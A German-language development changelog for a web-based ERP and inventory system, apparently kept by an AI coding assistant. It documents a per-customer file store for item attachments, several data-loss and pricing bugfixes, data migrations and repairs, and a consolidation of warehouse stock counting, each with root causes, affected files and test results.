- **Wunsch:** Pro Beleg-Position Dateien hochladen (Verkaufsanfrage, Angebot, Einkaufsanfrage, Bestellung), dabei einen **Anzeigenamen** vergeben; die Dateien sollen beim jeweiligen Kunden hinterlegt und unter Stammdaten → Kunden → Drucksachen wiederfindbar und **durchsuchbar** sein.
- **Ausgangslage:** `attachments: List[Attachment]` gab es bereits in allen drei Item-Modellen und alle fünf Konvertierungen kopierten es mit — aber Upload-UI nur bei Verkaufs- und Einkaufsanfrage, Angebot gar nichts, Bestellung nur read-only. Kein Anzeigename, keine Kundensicht. Die Dateien lagen als Base64 **im Beleg-Dokument**: 16-MB-BSON-Limit pro Beleg (Einkaufsanfrage hatte gar kein Größenlimit), jede Konvertierung duplizierte den Blob, und `GET /sales-inquiries` lud bis zu 1000 Belege samt aller Base64-Daten.
- **Architektur:** Neue Collection **`customer_files`** (`id, customer_id, display_name, filename, file_type, file_size, file_data, content_hash, uploaded_at, uploaded_by(_name)`). Die Datei liegt genau einmal; `Attachment` ist nur noch eine **Referenz** (`file_id` + `display_name`-Snapshot). `Attachment.id` identifiziert die **Fundstelle**, `file_id` die **Datei** — dieselbe Datei darf in beliebig vielen Positionen liegen. Deshalb sind an den fünf Konvertierungen **null Zeilen** geändert: die Referenz wird wie bisher mitkopiert, nur eben billig statt als Blob-Duplikat.
- **`Attachment.file_data`/`file_type`/`file_size` auf `Optional` gelockert — blockierend, kein Nice-to-have:** `PurchaseOrderUpdate.items` ist `List[QuoteItem]` und damit pydantic-validiert; als Pflichtfeld hätte jedes `PUT /purchase-orders` mit Referenz-Anhängen einen 422er geworfen. Eigener Regressionstest dafür.
- **Rückwärtskompatibilität = Fallback *plus* Auto-Adoption:** Ein reiner Reader-Fallback rettet nur den Download — ein Legacy-Inline-Anhang taucht nie im Drucksachen-Tab auf, und der Fallback wird zum permanenten zweiten Schreibpfad (alter Bundle im Browser-Cache, Skripte). Deshalb hängt `adopt_inline_attachments` in **allen sieben Schreibpfaden** (`sales.py` POST/PUT VA, PUT Angebot, PUT AB; `purchase.py` POST/PUT EA, PUT Bestellung) und schreibt Inline-Blobs beim Speichern in die Ablage um. Bei `PUT /purchase-inquiries` **vor** der VA-Rückspiegelung, sonst landen die Blobs über `SYNC_PURCHASE_TO_SALES_FIELDS` auch in `sales_inquiries`.
- **Fundstellen per Live-Aggregation, bewusst kein `usages`-Array:** Positionen werden an über einem Dutzend Stellen geschrieben (6× PUT, davon eines in zwei Collections, 2 Nested-Updates, 5 Konvertierungen, 4× DELETE, dazu `deduplicate_inquiry_items`, das Positionen zusammenführt). Ein denormalisiertes Array müsste überall gediffed werden; jede vergessene Stelle erzeugt stille Drift genau im Feature, dem die Nutzer vertrauen sollen. Tragfähig wurde die Aggregation erst dadurch, dass in `items[].attachments` keine Blobs mehr liegen — die fünf projizierten `find`s sind leichter als der bestehende `GET /customers/{id}/documents`, der `credit_notes` und `packing_lists` unbegrenzt lädt. Die Suche filtert nach dem Zusammenbau in Python, weil Nutzer nach der **Belegnummer** suchen und die nicht am File-Dokument steht.
- **Sammelbestellung:** Der Kunde wird **pro Position** bestimmt (`item.source_customer_id || order.customer_id`, gesetzt in `purchase.py:779`) — im Uploader, in der Adoption und in der Aggregation. Eine Datei an Position 3 gehört ihrem Herkunftskunden, nicht dem Sammel-Header.
- **Transportformat Base64-JSON, nicht multipart:** Das Speicherformat ist ohnehin Base64, das Frontend liest per `FileReader` sowieso eine Data-URL, und `POST /email-attachments` ist der Präzedenzfall. Die Dateisystem-Uploads (Fracht, Eingangsrechnungen) sind eine getrennte Welt und bleiben unberührt.
- **Größenlimit 10 MB** server- und clientseitig. Das 16-MB-BSON-Limit wandert vom Beleg auf das einzelne File-Dokument (Base64 → harter Deckel bei ~12 MB). Hebt das VA-Limit von 5 MB an und schließt die Lücke bei der Einkaufsanfrage, die vorher **gar keins** hatte — dort konnte ein 20-MB-PDF den kompletten Beleg unspeicherbar machen.
- **Endpunkte** (`routes/customer_files.py`, neu): `POST /customer-files` · `GET /customer-files/{id}` · `GET /customer-files/{id}/download` (mit `?token=`, RFC-5987-`filename*` für Umlaute) · `GET /customers/{id}/files?q=&document_type=` · `DELETE /customer-files/{id}` (**409**, solange eine Fundstelle existiert).
- **Löschsemantik:** Anhang an der Position entfernen löscht die Datei **nicht** — sie bleibt beim Kunden hinterlegt. Das ist die Konsequenz aus „wird beim Kunden hinterlegt" und steht als Tooltip an der Aktion.
- **Frontend-Entdopplung:** Der `FileReader`-Block lag **viermal** im Code mit divergierenden Limits und accept-Listen. Jetzt: `shared/useAttachmentUpload.js` (Upload) + `shared/AttachmentUploader.jsx` (UI inkl. Anzeigename-Dialog, `compact`- und `readOnly`-Variante) + `utils/downloadAttachment.js` (Endpunkt bei `file_id`, `data:`-URL bei Legacy). `shared/AttachmentList.js` bleibt als reiner Viewer und nutzt denselben Download.
- **Anzeigename per Dialog vor dem Upload**, nicht inline am fertigen Chip: `window.prompt` ist verboten (Sandbox-Iframe), `useConfirm` kann keine Eingabe, und ein nachträgliches Umbenennen bräuchte ein zusätzliches `PATCH` — der Drucksachen-Tab ist read-only, es gäbe also keinen Ort zum Korrigieren. „Abbrechen" bricht **vor** dem Upload ab, es entsteht keine unbenannte Karteileiche.
- **Neu mit Upload-UI:** Angebot **und Auftragsbestätigung** (beide nutzen `QuoteItemCard`) sowie Bestellung. Der Upload-Button ist deaktiviert, solange kein Kunde gewählt ist — die Datei wird vor dem Speichern des Belegs hochgeladen.
- **Drucksachen-Tab:** `customer-detail/documents/` (Shell + `CustomerFilesSection.jsx` + unverändert verschobene `DocumentsHistorySection.jsx`). Oben Suche (Anzeigename/Dateiname/Belegnummer/Artikel) + Belegart-Filter inkl. „Ohne Beleg", darunter die bestehende Beleg-Historie. **Stolperstein:** Der Cache-Guard `if (!documentsData)` der anderen Tabs darf für die Dateiliste nicht greifen, sonst friert die Suche ein — eigener Effekt mit 300 ms Debounce.
- **Blockierender Nebenfund:** `downloadViaServerUrl` (`utils/downloadFile.js:21`) machte `if (!base || !token) return false` — bei leerem `REACT_APP_BACKEND_URL` (laut CLAUDE.md §8 „relatives /api", so macht es `App.js:56` auch) schlug damit **jeder** Download fehl, auch die bestehenden PDF-Downloads. Fallback auf `/api` ergänzt.
- **Migration:** `scripts/migrate_attachments_to_customer_files.py` (idempotent, `--dry-run`) über die fünf Beleg-Collections, nutzt dieselbe `adopt_inline_attachments`-Funktion wie die Laufzeit. Dedupe über `sha256(file_data) + customer_id` → eine durch VA→ANG→BEST gewanderte Datei landet einmal in der Ablage, alle Fundstellen teilen eine `file_id`. Legt die Indizes auf `customer_files` an (das Repo hatte bisher **keinen einzigen** `create_index`). **Reihenfolge: erst Code deployen, dann migrieren** — vorher migrieren bräche die Downloads im alten Frontend.
- **Betroffene Dateien:** neu `backend/utils/attachments.py` (reine Helfer — `services/` darf nicht auf `routes/` zeigen, sonst Import-Zyklus), `backend/routes/helpers/attachments.py` (DB-Teil), `backend/routes/customer_files.py`, `backend/scripts/migrate_attachments_to_customer_files.py`, `frontend/src/utils/downloadAttachment.js`, `frontend/src/components/shared/{useAttachmentUpload.js,AttachmentUploader.jsx}`, `frontend/src/components/customer-detail/documents/*`. Geändert: `models/common.py`, `models/__init__.py`, `routes/{main_router,sales,purchase}.py`, `routes/helpers/__init__.py`, `services/email_service.py` (Mail zeigt jetzt den Anzeigenamen, Anhänge über `resolve_attachment_contents` mit **einem** Query statt N+1), `frontend/src/utils/downloadFile.js`, `shared/AttachmentList.js`, VA-/EA-Formular + -Detail, `QuoteItemCard.js`, `OrderItemCard.js`, `PurchaseOrderDetailPage.js`, `CustomerDetailPage.js`, `useCustomerDetail.js`.
- **Verifikation:** `tests/test_attachment_helpers.py` (28 Unit-Tests, kein Server) — Label/Dedupe/Adoption inkl. kaputter Base64 und Legacy-`data`-Feld, Fundstellen-Mapping mit Fremdkunden-Ausschluss, „eine Datei → drei Fundstellen", Suche, `resolve_attachment_contents` mit **genau einem** DB-Roundtrip (N+1-Schutz) und die `PurchaseOrderUpdate`-422-Regression. `tests/test_customer_files.py` (17 Integrationstests) — Upload/Validierung (404/400/413), Download mit `?token=` byteidentisch, ohne Token 401, Umlaut-Header, Fundstellen nach dem Speichern, Beleg trägt **kein** Base64 mehr, Konvertierung ergibt eine Zeile mit zwei Fundstellen, Suche + Filter, Adoption eines Inline-Anhangs, Löschschutz 409 → nach Entfernen der Referenz 200 bei weiterhin hinterlegter Datei. Migration gegen eine Scratch-DB zweimal gelaufen (2. Lauf: 0 migriert, 0 neu). Alle reinen Unit-Suiten zusammen: **81 passed**. `npx craco build` → „Compiled successfully", `no-undef`-Lauf über `src/**`: **0 Fehler**.
- **Nebenbefund, nicht angefasst:** `customers.py:313` fragt `db.packing_lists` ab — diese Collection wird nirgends geschrieben (real: `packing_items`), der Packlisten-Teil der Beleg-Historie ist also immer leer.

### Bugfix: Druckmotiv und Materialoptik gingen bei Einkaufsanfrage → Angebot verloren – COMPLETED 2026-08-10
- **Meldung:** „Wenn ich Einkauf/Anfrage in ein Verkauf/Angebot konvertiere, geht das Druckmotiv verloren."
- **Befund war breiter als gemeldet:** Betroffen war nicht nur `print_motif`, sondern genauso `material_look`. In der DB nachgewiesen: **alle sechs** Einkaufsanfragen und **alle vier** Angebote hatten beide Felder leer, während die Verkaufsanfragen sie korrekt trugen (`dm`/`dm2`, `mo1`/`mo2`).
- **Root-Cause:** `PurchaseInquiryDetailPage.saveInquiry` baut die Positionen aus einer **expliziten Feldliste** — `print_motif` und `material_look` fehlten darin. Da `PUT /purchase-inquiries/{id}` die `items` **als Ganzes** ersetzt, verschwanden beide Felder beim ersten Speichern der Einkaufsanfrage still aus der Collection. Die Konvertierung `purchase.py::convert-to-quote` ist unschuldig: sie kopiert `print_motif` (`:1921`) korrekt — zu diesem Zeitpunkt war der Wert nur längst weg. Sichtbar wurde der Verlust deshalb erst eine Station später.
- **Diagnose-Detail, das den Ausschlag gab:** Die Keys waren in Mongo nicht `null`, sondern **komplett abwesend**. Ein über das Pydantic-Modell geschriebenes Dokument (so läuft die VA→EA-Konvertierung) trägt den Key immer, notfalls mit `null`. Abwesend heißt also: ein Roh-Dict-`$set` hat ihn entfernt — das grenzte den Verursacher eindeutig auf den PUT der Detailseite ein.
- **Fix 1 (Ursache):** `print_motif` und `material_look` in die Whitelist von `saveInquiry` ergänzt, mit Kommentar, dass die Liste vollständig sein muss.
- **Fix 2 (Klasse statt Einzelfall):** Neue Konstante `PRESERVED_ITEM_SPEC_FIELDS` und Helper `preserve_omitted_item_fields` in `routes/purchase.py`; `update_purchase_inquiry` übernimmt weggelassene Kern-Spezifikationsfelder aus dem Bestand, statt sie zu löschen. **Weglassen heißt jetzt „nicht zuständig", Leeren geht weiterhin über ein explizit mitgeschicktes `null`.** Das war nötig, weil genau diese Falle schon einmal zugeschlagen hat (`color_count`/`print_sides`, Eintrag vom selben Tag) — eine unvollständige Feldliste im Frontend darf keine Daten mehr vernichten können. Die im PRD offengelassene Notiz „`update_purchase_inquiry` ersetzt `items` per `$set` ohne Merge" ist damit für die Spezifikationsfelder erledigt.
- **Altdaten repariert:** `scripts/repair_lost_print_motif_material_look.py` (idempotent, `--dry-run`) schreibt die Werte aus der Verkaufsanfrage zurück — Zuordnung `purchase_inquiries.sales_inquiry_id` bzw. `sales_quotes.inquiry_id` → `sales_inquiries`, Position über `position_number`. Gesetzt wird nur, was leer ist. Gelaufen: **10 Belege, 20 Felder**; zweiter Lauf meldet 0. Die Verkaufsanfragen waren unbeschädigt, weil der Rück-Sync seit dem Vortag nur mitgeschickte Felder übernimmt (`if key in p_item`) — ohne diesen Guard wäre auch die Quelle weg gewesen.
- **Betroffene Dateien:** `frontend/src/components/purchase/PurchaseInquiryDetailPage.js`, `backend/routes/purchase.py`, neu `backend/scripts/repair_lost_print_motif_material_look.py`, `backend/tests/test_preserve_item_spec_fields.py`.
- **Verifikation:** 7 Unit-Tests (`test_preserve_item_spec_fields.py`) — Erhalt bei Auslassung, explizites `null` leert weiterhin, expliziter Wert gewinnt, Zuordnung über `position_number` wenn die ID abweicht, neue Position bleibt unangetastet, **alle 20 Kern-Felder** einzeln geprüft (Schutz gegen eine unvollständige Konstante). Zusätzlich gegen die laufende API bewiesen: ein PUT, das die beiden Felder wie früher wegließ, erhält sie jetzt (`EA-2026-00006`, Vorzustand danach zurückgeschrieben). Alle Unit-Suiten: **88 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Bugfix: Auftragsbestätigung zeigte Einkaufs- statt Angebotspreis – COMPLETED 2026-08-10
- **Meldung:** „Der Auftragsbestätigungspreis stimmt nicht mit dem Angebot überein, sondern eher mit dem von der Bestellung. Es sollte aus dem dazugehörigen Angebot den Preis übernehmen."
- **Root-Cause:** Es gibt **zwei** Wege zu einer Auftragsbestätigung. `POST /sales-quotes/{id}/convert-to-confirmation` (`sales.py:829`) nimmt korrekt die Angebotspositionen. Der zweite Weg — Auto-Anlage beim Statuswechsel einer Bestellung auf `ordered` (`purchase.py::update_purchase_order`) — nahm dagegen `items = existing.get("items", [])`, also die **Bestellpositionen**. Die tragen bewusst EK-Preise: `sales.py::convert-to-purchase-order` setzt `total_price` explizit aus `purchase_price_per_1000` („Sicherstellen: total_price immer EK-basiert für Bestellungen"). Der Kunde bekam damit den Einkaufspreis bestätigt. In der DB: **alle 32** Auftragsbestätigungen stammten aus diesem Weg (`purchase_order_id` gesetzt), mit `purchase_price_per_1000` und ohne jeden VK.
- **Fix:** Neuer Helper `resolve_confirmation_items` in `routes/purchase.py`; die Auto-Anlage holt die Positionen aus dem verknüpften Angebot und rechnet die Summen mit `utils.pricing.recalculate_totals(quote_status="approved")` — dieselbe Logik wie der Angebotsweg, damit nach der Freigabe die über `selected_quantity` gewählte Variante zählt. Ohne auflösbares Angebot bleibt die alte Berechnung als Fallback, unauffindbare Einzelpositionen bleiben unverändert stehen.
- **Sammelbestellung war der eigentliche Knackpunkt:** `combine_purchase_orders` nummeriert die Positionen **neu durch** (1..n) und setzt im Kopf `sales_quote_id` = das Angebot der *ersten* Teilbestellung. Ein naives „Kopf-Angebot + gleiche `position_number`" hätte Position 2 den Preis eines **fremden Kunden** gegeben — schlimmer als der ursprüngliche Fehler. Die Auflösung geht deshalb je Position über `source_order_number` → Ursprungsbestellung → deren `sales_quote_id`, und findet die Angebotsposition über die unveränderte Item-`id` (`combine` kopiert die Position 1:1 und ändert nur `position_number`). Die Durchnummerierung der Sammelbestellung und die Herkunftsfelder bleiben erhalten.
- **Kein Handlungsbedarf bei Adresse/Zahlungsziel:** Die Auto-Anlage setzt `delivery_address`/`payment_terms` nicht, aber `GET /order-confirmations/{id}` backfillt beides aus dem Kunden (`sales.py`). Bewusst so belassen.
- **Altdaten nicht repariert (bewusst):** Von den 32 bestehenden Auftragsbestätigungen tragen nur **4** überhaupt eine `sales_quote_id`; die übrigen 28 haben keine Angebotsverknüpfung und sind maschinell nicht auflösbar. Alle 32 tragen denselben Dummy-Wert (EK 100, Position 2000) — es sind Testbelege. Neue Auftragsbestätigungen sind korrekt.
- **Betroffene Dateien:** `backend/routes/purchase.py`, neu `backend/tests/test_confirmation_prices_from_quote.py`.
- **Verifikation:** 8 Unit-Tests — Preis kommt aus dem Angebot statt aus der Bestellung, Summen VK-basiert, gewählte Variante gewinnt nach Freigabe, **Sammelbestellung löst je Position ihr eigenes Angebot auf**, unauffindbare Position bleibt erhalten, Bestellung ohne Angebot fällt zurück, je ein DB-Zugriff pro Angebot (N+1-Schutz). Zusätzlich gegen die laufende API die komplette Kette gebaut (VA → Angebot VK 250/1.000 → Bestellung EK 90/1.000 → `ordered`): die AB weist **2.500,00 €** aus statt der 900,00 € der Bestellung; Testbelege danach entfernt, Nummernkreise ohne Lücke. Alle Unit-Suiten: **96 passed**. `npx craco build` grün.
- **Stolperstein für spätere Tests:** `POST /api/sales-quotes` existiert **nicht** — Angebote entstehen ausschließlich per Konvertierung (aus Verkaufs- oder Einkaufsanfrage). Ein direkter POST liefert 405.

### Feature: Anhänge beim RPT-Import aus Bestellungen übernehmen – COMPLETED 2026-08-10
- **Wunsch:** Beim Import von RPT-Infos aus einer früheren Bestellung (Verkauf → Anfragen) soll gefragt werden, ob die Anhänge der Bestellposition mit übernommen werden.
- **Vorher:** `importSelectedPoItems` setzte für neue Positionen hart `attachments: []` — die Anhänge der Bestellung gingen kommentarlos verloren.
- **UI:** Im Import-Modal erscheint je Bestellposition **mit** Anhängen eine Checkbox „Anhang mit übernehmen?" samt Auflistung der Anzeigenamen. Standardmäßig **angehakt** (der Wunsch ist ja die Übernahme), abwählbar je Position. Ohne gewählten Kunden ist sie deaktiviert mit Hinweis — die Datei braucht einen Zielkunden.
- **Stolperstein beim Markup:** Die Positionszeile ist ein `<label>`. Eine zweite Checkbox darin hätte beim Klick auch die Positions-Checkbox umgeschaltet. Der Anhang-Block liegt deshalb bewusst **außerhalb** des Labels, beide sind Geschwister in einem umschließenden `<div>`.
- **Fremder Kunde — der eigentliche fachliche Punkt:** Die Bestellsuche (`/purchase-orders/search/by-number`) filtert **nicht** nach Kunde, man kann also aus der Bestellung eines anderen Kunden importieren. Eine bloß kopierte Referenz hinge dann an der Position, wäre aber in den Drucksachen des Zielkunden unsichtbar, weil `customer_files.customer_id` weiter auf den Ursprungskunden zeigt. Neuer Endpunkt **`POST /customer-files/{id}/copy`** legt die Datei zusätzlich beim Zielkunden ab; bei gleichem Kunden oder gleichem Inhalt entsteht nichts Neues (`store_customer_file` dedupliziert über `(customer_id, content_hash)`). Der Kunde je Position wird über `item.source_customer_id || order.customer_id` bestimmt — Sammelbestellungen führen fremde Positionen.
- **Merge-Fall mitgedacht:** Trifft der Import auf eine bestehende Position (gleicher Fingerprint → RPT-Info wird nur ergänzt), werden die Anhänge **angehängt** statt ersetzt, dedupliziert über `file_id`.
- **Sonstiges:** `importSelectedPoItems` ist jetzt `async` (serverseitige Kopien) — der Bestätigen-Button sperrt währenddessen und zeigt „Wird importiert…", damit kein Doppelklick zwei Importe auslöst. Einzelne fehlgeschlagene Kopien überspringen nur die betroffene Datei, statt den ganzen Import abzubrechen. Legacy-Inline-Anhänge ohne `file_id` werden übersprungen (nicht referenzierbar). Die Toast-Meldung nennt die Zahl der übernommenen Anhänge.
- **Betroffene Dateien:** `backend/routes/customer_files.py`, `frontend/src/components/sales/salesinquiry/useSalesInquiries.js`, `frontend/src/components/sales/salesinquiry/InquiryPoImportModal.js`, `frontend/src/components/sales/SalesInquiriesPage.js`, `backend/tests/test_customer_files.py`.
- **Verifikation:** 3 neue Integrationstests — Kopie beim *gleichen* Kunden liefert dieselbe `id` (kein Duplikat), Kopie zu einem anderen Kunden erzeugt einen eigenen Eintrag, ist dort in den Drucksachen auffindbar und dedupliziert beim zweiten Aufruf; unbekannter Zielkunde → 404, fehlende `customer_id` → 400. `test_customer_files.py` gesamt **20 passed**, alle Unit-Suiten **96 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Bugfix: Positions-Anhänge verloren beim Speichern der Verkaufsanfrage ihre Datei-Referenz – COMPLETED 2026-08-10
- **Meldung:** Nach dem RPT-Import „ist bei Stammdaten/Kunden/Drucksachen der Name anders. Die Datei ist richtig, aber da steht kein Beleg zugeordnet."
- **Root-Cause — dieselbe Fehlerklasse zum dritten Mal:** `useSalesInquiries.handleSubmit` bildete die Anhänge über eine **Feldliste aus der Base64-Zeit** ab: `{id, filename, file_type, file_size, file_data, uploaded_at}` — ohne `file_id` und `display_name`. Beim Speichern blieb damit nur eine **tote Hülle** übrig: Dateiname und Größe, aber weder Referenz noch Inhalt. Die Datei lag korrekt in `customer_files`, die Position zeigte ins Leere.
- **Beide gemeldeten Symptome hatten diese eine Ursache:**
  - *„kein Beleg zugeordnet"* — `build_file_usages` schlüsselt über `file_id`; ohne die gibt es keine Fundstelle.
  - *„der Name ist anders"* — an der Position fiel `display_name` weg, `attachmentLabel` zeigte den Dateinamen; die Drucksachen zeigten weiter den Anzeigenamen aus `customer_files`.
- **Streubreite:** Über die Konvertierungen wanderten die Hüllen weiter — betroffen waren am Ende 16 Referenzen in Verkaufsanfragen, Angeboten, Auftragsbestätigungen, Einkaufsanfragen und Bestellungen.
- **Fix 1 (Ursache):** Anhänge werden unverändert durchgereicht (`attachments: pos.attachments || []`) statt neu zusammengesetzt. Eine Whitelist für ein Objekt, das ohnehin schon die richtige Form hat, ist reine Fehlerquelle.
- **Fix 2 (Klasse statt Einzelfall):** `relink_orphan_attachment` in `routes/helpers/attachments.py`; `adopt_inline_attachments` — das in **allen** Schreibpfaden hängt — bindet eine Referenz ohne `file_id` **und** ohne `file_data` wieder an ihre Datei. Zuordnung über **genau einen** Treffer bei `(customer_id, filename, file_size)`; bei mehreren Kandidaten bleibt die Hülle stehen. Lieber sichtbar kaputt als falsch verknüpft.
- **Altdaten repariert:** `scripts/repair_orphan_attachment_refs.py` (idempotent, `--dry-run`) nutzt dieselbe Funktion. Gelaufen: **16 geheilt, 0 offen**; zweiter Lauf meldet 0. Danach im Drucksachen-Tab geprüft: alle Dateien zeigen ihre Belege (eine Datei bis zu 5 Fundstellen über die ganze Kette), und Position und Drucksachen zeigen denselben Namen. Die zwei verbleibenden „keinem Beleg zugeordnet" sind echte Fälle — hochgeladen, aber nie an einer gespeicherten Position verwendet.
- **Muster, das sich jetzt dreimal wiederholt hat** (`color_count`/`print_sides`, `print_motif`/`material_look`, `file_id`/`display_name`): eine explizite Feldliste im Frontend trifft auf einen Endpunkt, der die Positionen **als Ganzes ersetzt**. Weder `craco build` noch der `no-undef`-Lauf sehen so etwas — auffallen kann es erst am Datenverlust. Gegenmittel ist beides: keine Whitelist, wo Durchreichen genügt, und ein serverseitiger Schutz im Schreibpfad.
- **Betroffene Dateien:** `frontend/src/components/sales/salesinquiry/useSalesInquiries.js`, `backend/routes/helpers/attachments.py`, `backend/routes/helpers/__init__.py`, neu `backend/scripts/repair_orphan_attachment_refs.py`, `backend/tests/test_attachment_helpers.py`.
- **Verifikation:** 5 neue Unit-Tests — Heilung bei eindeutigem Treffer (Fundstellen-ID bleibt erhalten), keine Heilung bei zwei Kandidaten, bei fremdem Kunden oder abweichender Größe, und eine intakte Referenz wird nicht angefasst. `test_attachment_helpers.py` **33 passed**, alle Unit-Suiten **101 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Lagerbestand: Zählweise vereinheitlicht, Tab auf den Aggregations-Endpunkt umgestellt, tote Bestands-Collections entfernt – COMPLETED 2026-08-11
- **Ausgangslage:** Für denselben Lagerbestand gab es zwei Wahrheiten. `GET /api/internal-warehouse-stock` aggregierte serverseitig und zählte `versendet` als `in_stock` — also **ausgelagerte Ware als Bestand**. Der Tab `logistics/StockTab.js` nutzte den Endpunkt gar nicht: er lud `GET /packing-items` **komplett**, filterte clientseitig auf den Lager-Kunden und warf `versendet` raus. Zwei Zahlen für dieselbe Frage, je nachdem wen man fragt.
- **Erschwerend die Feldnamen:** Der Endpunkt hieß `in_production` für Status `offen`, `ready` für `fertig` und `in_stock` ausgerechnet für `versendet`. Drei von vier Namen sagten etwas anderes als der Status, den sie zählten.
- **Fix 1 — eine Zählweise:** `services/logistics_service.py::STOCK_STATUSES = ("offen", "in_verpackung", "fertig")` ist jetzt die einzige Quelle. `versendet` wird bereits im `$match` ausgeschlossen — ein Artikel, von dem nur noch Versendetes existiert, taucht gar nicht mehr auf. Die Antwortschlüssel heißen **exakt wie die Item-Status**, damit Name und Bedeutung nicht mehr auseinanderlaufen können.
- **Fix 2 — der Tab nutzt den Endpunkt:** Damit das ohne Funktionsverlust geht, liefert die Aggregation jetzt auch, was der Detailbereich rendert: ein `reference`-Objekt (Maße, Material-Optik, Druckmotiv, Gewicht/1.000, Verp.-Typ) und `history`/`history_count` (die `warehouse_notes` aller Items der Gruppe, zu einzelnen Zeilen aufgelöst, neueste zuerst, gedeckelt auf 50). Statt aller Packing-Items gehen nur noch die aggregierten Zeilen über die Leitung; der zweite Request auf `/customers/internal-warehouse` entfällt, weil `warehouse_customer: null` dieselbe Aussage trägt.
- **Nebenbefund mitgefixt:** `material_look` und `print_motif` stehen **nicht** auf dem Packing-Item, sondern auf der Artikel-Variante — die Produkt-Infos im Detailbereich zeigten dort seit jeher `—`. Die Aggregation löst beide jetzt über die Variante auf. Das Gewicht kommt bewusst aus `enrich_packing_items_with_shipping_info` (auf die Referenz-Items angewandt), damit keine zweite Gewichtslogik entsteht.
- **Fix 3 — Karteileiche `stock` / `stock_movements` entfernt:** Beide Collections hatten nie eine UI-Anbindung. `stock`-Sätze wurden bei jedem Artikel/Varianten-Insert mit `quantity=0` geschrieben und danach nie verändert, `stock_movements` blieb leer (der einzige schreibende Endpunkt wurde von keinem Client aufgerufen). Entfernt: 4 Routen in `articles.py`, Modelle `Stock`/`StockMovement`/`StockMovementCreate`, Enum `MovementType`, die beiden `db.stock.insert_one`-Aufrufe, der Index-Check-Eintrag und die Collection-Anlage in `mongodb/init/init-business-central.js`. **Musterlager (`sample_articles`/`sample_movements`) ist davon unberührt** — das ist ein eigenes, produktiv genutztes System.
- **Folge fürs Dashboard (mit dem Nutzer abgestimmt):** Die Kacheln „Niedrige Bestände" und „Bewegungen (7 Tage)" hingen an genau diesen toten Collections und zeigten Unsinn — `Stock.quantity` hat den Default `0`, die Kachel zählte also schlicht **alle je angelegten Varianten** als niedrigen Bestand, samt oranger Warnung „X Produkte haben niedrige Bestände". Beide Kacheln und das Banner sind raus, ersetzt durch eine Kachel **„Lagerbestand"** mit `DashboardStats.warehouse_stock_quantity` = Summe der eingelagerten Stück (`offen` beim Lager-Kunden) — dieselbe Zählweise wie der Logistik-Tab.
- **Migration:** `scripts/migrate_drop_legacy_stock_collections.py` (idempotent) droppt beide Collections; ein zweiter Lauf meldet „keine Änderung nötig". **Noch nicht ausgeführt** — der Code läuft auch ohne, die Collections liegen dann nur ungenutzt herum.
- **Betroffene Dateien:** `backend/services/logistics_service.py`, `backend/routes/logistics.py`, `backend/routes/dashboard.py`, `backend/routes/articles.py`, `backend/routes/settings.py`, `backend/models/article.py`, `backend/models/enums.py`, `backend/models/settings.py`, `backend/models/__init__.py`, `mongodb/init/init-business-central.js`, neu `backend/scripts/migrate_drop_legacy_stock_collections.py`, `frontend/src/components/logistics/StockTab.js`, `frontend/src/components/Dashboard.js`, `backend/tests/test_internal_warehouse.py`, `tests/test_refactored_models.py`, `tests/test_routes_regression.py`, `backend_test.py`, `CLAUDE.md` (neu: §5.5a Lagerbestand).
- **Verifikation:** Tests gegen eine **Wegwerf-DB** (zweites Backend auf Port 8002, `DB_NAME=wawi_scratch_stock`, danach `drop_database`) statt gegen die echten Daten. `test_internal_warehouse.py` + `test_lager_pick.py` + `test_send_to_warehouse_split.py` **21 passed**, darunter zwei neue Tests: nur-versendete Artikel verschwinden komplett aus dem Bestand, und `reference`/`history` werden mitgeliefert. Dashboard- und Artikel-Regressionstests grün, `/api/internal-warehouse-stock` und `/api/dashboard` live gegen das Container-Backend geprüft. `npx craco build` grün, `no-undef` 0 Fehler. Die 9 Fehlschläge in `test_routes_regression.py`/`test_refactored_models.py` sind **pre-existing** (Tests auf `/api/shipments`, `/api/cost-centers`, `/api/packing-lists`, `/api/goods-receipts`, `processing-options`, `packaging-options`, `print_motifs` — Endpunkte, die es im Code nicht mehr gibt).

### Packlisten-Split mit Grund „Muster" bucht jetzt ins Musterlager – COMPLETED 2026-08-11 · ⚠️ SUPERSEDED am selben Tag (siehe nächster Eintrag: „Muster" ist kein Split-Grund mehr, sondern eine eigene Aktion)
- **Meldung:** „Was passiert wenn ich Muster bei der Packliste auswähle? Kommt es in Stammdaten/Muster an?"
- **Befund: nein.** In `apply_partial_split` wurde `reason` **nur** für `"Lagerware"` ausgewertet (Reroute auf den Lager-Kunden). Bei `"Muster"` landete das Wort ausschließlich im Notiztext des Restpostens — der blieb als offene Position beim Kunden in der Packliste stehen und wäre irgendwann an ihn rausgegangen. Das Musterlager sah davon nichts. Der Grund war also reine Dokumentation ohne Wirkung.
- **Fix:** Bei Grund „Muster" wird die Differenz ins Musterlager gebucht und **kein Restposten** angelegt. Das entspricht dem Wareneingang, wo die Mustermenge ebenfalls zurückbehalten wird und über `net_qty = received - sample_qty` gar nicht erst in die Logistik geht. Beides anzulegen hätte dieselbe physische Ware doppelt geführt.
- **Der eigentliche Knackpunkt — die Spezifikation fehlt am Packing-Item:** Muster werden über `generate_variant_property_hash` je Artikel/Variante gruppiert, und der Hash läuft über Material, Druck, Maße und `template_values`. Ein Packing-Item trägt davon nur die Maße. Ein Hash darauf wäre für *alle* Positionen eines Artikels identisch gewesen — sämtliche Muster wären in einem Topf gelandet, und der Musterartikel hätte ohne Material und Druck dagestanden. Neu ist deshalb `resolve_source_order_item(db, packing_item)`: löst über `purchase_order_id` + `position_number` die Bestellposition auf, die die vollständige Spec trägt.
- **Fallback statt stillem Verlust:** Ist die Bestellposition nicht auflösbar (Restposten eines Restpostens, Lager-Pick-Item — beide ohne `purchase_order_id`), wird wie bisher ein Restposten angelegt und das im Antwort-Text genannt (`sample_unresolved`). Die Menge verschwindet nie kommentarlos.
- **DRY:** Die Buchungslogik lag komplett in `routes/samples.py::create_sample_from_incoming`. Sie ist jetzt `services/sample_service.py::book_sample_in` (Upsert je `property_hash` + `SampleMovement`), genutzt von beiden Wegen — sonst hätte es zwei Musterlager-Wahrheiten gegeben. `build_dimensions` ist mitgewandert, `routes/samples.py` re-exportiert es.
